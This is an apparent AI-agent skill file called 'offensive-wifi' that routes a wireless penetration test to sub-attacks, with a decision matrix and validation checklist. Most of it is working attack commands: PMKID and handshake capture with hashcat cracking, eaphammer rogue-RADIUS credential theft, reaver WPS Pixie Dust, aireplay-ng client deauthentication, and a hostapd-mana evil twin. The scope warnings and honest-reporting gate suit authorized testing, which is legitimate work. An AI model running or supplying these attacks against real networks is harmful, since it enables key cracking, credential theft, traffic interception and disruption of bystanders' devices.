---
name: offensive-wifi
description: 'The 802.11 wireless attack umbrella — the router skill that scopes an air
  assessment and dispatches to the right sub-attack. Covers adapter and monitor-mode
  setup, passive airspace mapping, and classifying each BSSID by encryption to pick the
  path: WPA2-PSK handshake/PMKID capture and offline cracking, WPA3-SAE transition-mode
  downgrade and Dragonblood, WPA-Enterprise (802.1X/EAP) rogue-RADIUS credential theft,
  WPS Pixie Dust and PIN brute, deauth/disassoc client coercion, and evil-twin / KARMA /
  Mana captive-portal attacks. Encodes the honesty gate: seeing an SSID is not access, a
  captured handshake is not a password, and PMF/6 GHz kills several classic paths. Use
  when scoping a wireless pentest, war-driving an estate, deciding which 802.11 attack a
  target supports, or testing corporate wireless segmentation. Activates for wlan0mon,
  airmon-ng, airodump-ng, monitor mode, BSSID/ESSID, WPA2/WPA3/WPA-Enterprise/WPS, PMKID,
  evil twin, and hashcat -m 22000.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- wifi
- 802.11
- wireless
- monitor-mode
- aircrack-ng
- hashcat
- evil-twin
- WPA2
- ATT&CK-T1200
- ATT&CK-T1557
- ATT&CK-T1040
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1200
- T1557
- T1040
- T1110.002
related_skills:
- offensive-wifi-recon
- offensive-wpa2-psk
- offensive-wpa3-sae
- offensive-evil-twin
---
# Offensive: Wi-Fi / 802.11 Attacks

## When to Use

Use this skill at the top of any wireless engagement to scope the airspace and route to the
correct attack. Wi-Fi is not one attack — it is a family, and the right move is dictated
entirely by what each BSSID advertises. This skill is the dispatcher: get a monitor-mode
radio up, map the air passively, read the encryption/AKM and PMF on every in-scope AP, then
hand off to the specific sub-skill (`offensive-wpa2-psk`, `offensive-wpa3-sae`,
`offensive-wpa-enterprise`, `offensive-wps`, `offensive-evil-twin`).

High-value targets: consumer/SMB APs running WPA2-PSK (offline-crackable), transition-mode
WPA3 (downgradable), enterprise 802.1X with unpinned supplicant certs (rogue-RADIUS
credential theft), and any SOHO router still exposing WPS. Corporate segmentation tests hang
on whether a cracked guest/corp PSK or a stolen domain credential actually reaches internal
subnets.

**Authorization:** RF radiates past the target's walls and deauth/rogue-AP frames touch
devices you do not own. Confirm the SSIDs/BSSIDs, the physical area, and the specific active
techniques (deauth, rogue AP, PMKID association floods) are all in written scope. Many rules
of engagement forbid client deauth entirely.

## Prerequisites

- A monitor-mode + injection adapter matched to the target band: Atheros AR9271 (2.4 GHz),
  MediaTek MT7612U / Alfa AWUS036ACM (dual-band 5 GHz), a Wi-Fi 6E card for 6 GHz targets.
- `aircrack-ng` suite (`airmon-ng`, `airodump-ng`, `aireplay-ng`), `hcxdumptool` + `hcxtools`,
  `hashcat`, `mdk4`, `wash`/`reaver`, `hostapd` / `hostapd-mana`, `wifite`, `bettercap`.
- A cracking box with a GPU for `hashcat -m 22000` / `-m 5500`.
- The AP vendor/OUI and firmware where known (drives WPS and Dragonblood applicability).

## The Wireless Reality Gate (read first — non-negotiable)

Grounding discipline for the whole domain: **presence is not access.** Do not report a
network as compromised until you hold the key material or an intercepted secret.

**NOT a result:**
- Seeing an SSID/BSSID in `airodump-ng` — that is a beacon, working as designed.
- A captured 4-way handshake or PMKID — that is *crackable material*, not a recovered PSK.
- A version banner that maps to a CVE (Dragonblood, KRACK) — a hypothesis, not a break.
- A deauth or auth flood that knocks clients off — availability impact only, not key recovery.

**IS a result:**
- A PSK cracked in `hashcat` from a real handshake/PMKID.
- Corp credentials captured by a rogue RADIUS and cracked (`-m 5500` / `asleap`).
- A WPS PIN recovered (Pixie Dust or brute) yielding the PSK.
- A client that actually associated to your evil twin and handed over traffic or creds.

`PMF: required` and 6 GHz-only operation kill classic deauth and transition-mode downgrade —
recognize them early and pivot instead of grinding a dead path.

## Workflow

### Step 1 — Bring up a monitor-mode radio and verify injection
```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo iw reg set US                       # unlock the legal channels/TX you are authorized for
sudo aireplay-ng --test wlan0mon         # expect ~30/30 acks against nearby APs
iw list | grep -A8 "Supported interface modes"
```

### Step 2 — Map the airspace passively (do not deauth yet)
```bash
sudo airodump-ng wlan0mon --band abg --write recon --output-format pcap,csv
```
Record per BSSID: ESSID, channel, band, encryption, AKM, PMF, client MACs, RSSI, vendor OUI.
Full recon methodology lives in `offensive-wifi-recon`.

### Step 3 — Classify each AP and choose the path
Read the RSN IE to route precisely:
```bash
sudo iw dev wlan0mon scan | grep -A25 "SSID: TARGET" | grep -iE "RSN|Auth|PMF|WPS"
# AKM 00-0F-AC:2 = PSK  | :8 = SAE (WPA3) | :1/:3/:11/:12 = 802.1X (Enterprise)
# PSK+SAE both present  = transition mode (downgradable)
```
Use the encryption→attack matrix below to pick the sub-skill.

### Step 4 — WPA2-PSK path (most common)
```bash
# PMKID first (no client needed), fall back to 4-way handshake
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
hashcat -m 22000 hash.hc22000 wordlist.txt -r rules/best64.rule
```
Full detail in `offensive-wpa2-psk`. WPA3 transition mode downgrades into this same crack —
see `offensive-wpa3-sae`.

### Step 5 — WPA-Enterprise path (802.1X / EAP)
```bash
eaphammer --cert-wizard
eaphammer -i wlan0 --essid CorpWiFi --bssid AA:BB:CC:DD:EE:FF --auth wpa-eap --creds
hashcat -m 5500 netntlm.txt wordlist.txt -r rules/OneRuleToRuleThemAll.rule
```
Full detail in `offensive-wpa-enterprise`.

### Step 6 — WPS path (SOHO gear)
```bash
sudo wash -i wlan0mon                     # find WPS-enabled, unlocked APs
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1 -vvv   # Pixie Dust first
```
Full detail in `offensive-wps`.

### Step 7 — Coercion and evil-twin pivot
When you need a handshake now, or the encryption is uncrackable, coerce clients or clone the AP:
```bash
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
sudo hostapd-mana /tmp/mana.conf          # rogue AP / captive portal
```
See `offensive-deauth-disassoc` and `offensive-evil-twin`.

### Step 8 — Modern-band reality check
```bash
# 6 GHz / Wi-Fi 6E mandates WPA3 + PMF and forbids transition mode
sudo iw dev wlan0mon scan | grep -E "freq: 59[0-9]{2}|freq: 6[0-9]{3}|freq: 7[01][0-9]{2}"
```
If the AP is 6 GHz-only and pure WPA3, downgrade/deauth are dead — pivot to evil-twin
credential phishing or another target.

## Encryption → Attack Matrix

| AP advertises | Primary attack | Sub-skill |
|---------------|----------------|-----------|
| WPA2-PSK | PMKID / 4-way capture → offline crack | `offensive-wpa2-psk` |
| WPA2/WPA3 transition (PSK+SAE) | WPA2-only rogue clone → downgrade → crack | `offensive-wpa3-sae` |
| WPA3-SAE only (patched) | Not offline-crackable — evil-twin phish / Dragonblood if unpatched | `offensive-wpa3-sae` |
| WPA-Enterprise (802.1X/EAP) | Rogue RADIUS → capture+crack MSCHAPv2, or cert theft | `offensive-wpa-enterprise` |
| WPS enabled + unlocked | Pixie Dust offline, then PIN brute | `offensive-wps` |
| Open / known-PSK | Evil twin + captive portal + MITM | `offensive-evil-twin` |

## Validation Gate (before reporting)

1. **What did you actually recover?** A cracked PSK (show the `hashcat` hit), captured+cracked
   enterprise creds, a recovered WPS PIN/PSK, or a client that associated to your AP and
   yielded traffic/creds. A beacon sighting or a raw handshake is not a finding.
2. **What does the victim lose?** Full network key (all traffic decryptable, lateral entry),
   a domain credential (AD foothold), or only availability (deauth DoS). State which — the
   severity gap is enormous.
3. **Reproducible in scope?** BSSID live, PMF/band as recorded, the crack/capture repeatable
   from these steps by a second operator, all within the authorized area and SSID list.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Monitor mode** | Radio state that captures all 802.11 frames on a channel, not just those addressed to it |
| **AKM suite** | RSN "Auth Key Management" selector — identifies PSK (00-0F-AC:2), SAE (:8), or 802.1X |
| **PMKID** | Pairwise Master Key ID in the AP's first handshake message — crackable without a client |
| **PMF (802.11w)** | Protected Management Frames — authenticates deauth/disassoc; mandatory in WPA3 |
| **Transition mode** | AP offering WPA2-PSK and WPA3-SAE at once — the downgrade surface |
| **hc22000** | hashcat's unified WPA/WPA2 hash-line format (mode 22000) from `hcxpcapngtool` |

## Tools & Systems

- **aircrack-ng suite** — `airmon-ng` (monitor mode), `airodump-ng` (capture), `aireplay-ng` (deauth/inject)
- **hcxdumptool + hcxtools** — PMKID/handshake capture and `hc22000` conversion
- **hashcat** — offline crack (`-m 22000` WPA, `-m 5500` NetNTLMv1/MSCHAPv2)
- **wifite** — automation wrapper that chains capture→crack across visible targets
- **hostapd-mana / eaphammer / wifiphisher** — rogue AP, rogue RADIUS, captive portal
- **wash / reaver / bully / pixiewps** — WPS discovery and PIN/Pixie-Dust attack
- **mdk4 / bettercap** — deauth/flood primitives and post-association MITM

## Common Pitfalls

- **Treating a beacon or a raw handshake as access.** It is crackable material at best — the
  PSK is only "recovered" when `hashcat` prints it.
- **Deauthing a PMF-required AP.** Management frames are protected; classic deauth silently
  fails. Read PMF before you inject.
- **Chasing transition-mode downgrade on 6 GHz.** The spec forbids it there — check the band.
- **Blanket/broadcast deauth for a handshake.** A single targeted 3–5 burst is enough and far
  quieter; broadcast trips WIDS in seconds.
- **Trusting version→CVE mapping for Dragonblood/KRACK.** Vendors backport silently — measure,
  do not infer.
- **Skipping recon.** Attacking the wrong BSSID, band, or PMF posture wastes the window and
  burns detection budget.

## Related Skills & Chains

- **offensive-wifi-recon** — always first; builds the target map every path below depends on.
- **offensive-wpa2-psk** / **offensive-wpa3-sae** — the PSK crack and the WPA3 downgrade into it.
- **offensive-wpa-enterprise** — 802.1X rogue-RADIUS credential theft and cert-theft paths.
- **offensive-wps** — the SOHO shortcut when WPS is exposed.
- **offensive-deauth-disassoc** / **offensive-evil-twin** — coercion and rogue-AP interception,
  used to force handshakes or to pivot when the crypto is uncrackable.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (aircrack-ng, ZerBea/hcxtools, Vanhoef's KRACK/FragAttacks/Dragonblood work) and the
IEEE 802.11-2020 / Wi-Fi Alliance WPA2/WPA3 specifications.*
